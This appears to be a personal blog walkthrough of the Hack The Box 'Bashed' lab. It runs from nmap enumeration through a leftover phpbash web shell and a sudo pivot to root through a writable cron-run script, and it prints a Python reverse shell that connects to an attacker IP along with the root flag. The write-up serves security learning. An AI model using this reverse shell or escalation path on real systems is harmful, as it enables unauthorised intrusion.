---
title: "Hackthebox Bashed Walkthrough"
description: "Hackthebox Bashed Walkthrough"
date: 2026-12-17 23:40:02 +0530
categories: [Walkthrough]
tags: [hackthebox,Bashed,Walkthrough,Linux]
image :
    path : /assets/img/bashed/banner.png
---

- Bashed is a Linux Easy Level Machine . the developer left a `phpbash` web shell sitting on the server , from there we pivot to another user through a password-less `sudo` , and then a root cron job running scripts gets us root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB/Bashed]
â””â”€$ nmap -sC -sV -p- 10.10.10.68 --min-rate=2000 
Nmap scan report for 10.10.10.68
Host is up (0.40s latency).
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Arrexel's Development Site
```

![](/assets/img/bashed/20250616070359.png)

![](/assets/img/bashed/20250616070414.png)

- only port `80` is open , `Arrexel's Development Site` . the title is actually a big hint , because `Arrexel` is the author of a tool called `phpbash` , a standalone semi-interactive web shell . so the dev probably tested it on this very server and left it behind .

![](/assets/img/bashed/20250616083203.png)

- a quick directory brute force reveals a `/dev/` directory and inside it there is `phpbash.php` . opening it drops me straight into a web shell running as `www-data` , no exploitation needed .

![](/assets/img/bashed/20250616083241.png)

![](/assets/img/bashed/20250616083258.png)

![](/assets/img/bashed/20250616083322.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- to make life easier i use the phpbash shell to send myself a proper reverse shell and upgrade it with python

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![](/assets/img/bashed/20250616083419.png)

![](/assets/img/bashed/20250616083428.png)

- now as `www-data` i run `sudo -l` and it shows i can run commands as the user `scriptmanager` without any password

![](/assets/img/bashed/20250616084348.png)

![](/assets/img/bashed/20250616084359.png)

```
sudo -u scriptmanager /bin/bash
```

![](/assets/img/bashed/20250616084333.png)

- i grab the user flag from arrexel's home and switch over to `scriptmanager` .

![](/assets/img/bashed/20250616084441.png)

![](/assets/img/bashed/20250616084459.png)

![](/assets/img/bashed/20250616084558.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- as `scriptmanager` i run linpeas and look around . there is an unusual directory `/scripts` which is owned by scriptmanager , and inside it there is a `test.py` and a `test.txt` . the `test.txt` keeps getting updated with the output of `test.py` , which means something is running that script on a schedule .

![](/assets/img/bashed/20250616085114.png)

![](/assets/img/bashed/20250616091737.png)

- checking the file ownership , `test.txt` is owned by `root` , so the cron job executing `test.py` is running as root . since i own the `/scripts` directory , i just overwrite `test.py` with a python reverse shell

```
import socket,pty,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.14.5",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/sh")
```

![](/assets/img/bashed/20250616092637.png)

- i start my listener and wait a few seconds for the cron to fire , and the shell comes back as root

```
# whoami
root
# cat /root/root.txt
be60e43113fd9f25d66f9cc63f771903
```

![](/assets/img/bashed/20250616092734.png)

- and that's Bashed done . a left-behind web shell for the foothold and a root cron job in a directory we control for the escalation .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
